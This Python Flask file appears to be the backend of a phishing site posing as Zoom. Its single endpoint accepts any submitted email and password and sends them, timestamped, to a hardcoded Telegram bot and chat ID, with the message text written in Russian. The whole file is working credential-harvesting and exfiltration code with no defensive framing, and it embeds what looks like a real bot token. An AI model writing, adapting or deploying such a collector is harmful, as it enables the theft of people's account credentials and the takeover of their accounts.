from flask import Flask, request, jsonify
from flask_cors import CORS
import requests
from datetime import datetime

app = Flask(__name__)
CORS(app)

TOKEN = "8885995971:AAHILH6yYl2ZpAacgMrCPmM0dZrucS5wi6E"
CHAT_ID = "7169848058"

@app.route('/send', methods=['POST'])
def send_to_telegram():
    try:
        data = request.get_json()
        email = data.get('email', '').strip()
        password = data.get('password', '').strip()

        text = f"""🆕 Новая заявка в Zoom!

📧 Email: {email}
🔑 Пароль: {password}
🕒 Время: {datetime.now().strftime('%d.%m.%Y %H:%M:%S')}
"""

        url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
        response = requests.post(url, json={"chat_id": CHAT_ID, "text": text})

        return jsonify({"success": True})

    except Exception as e:
        print("Ошибка:", e)
        return jsonify({"success": False}), 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
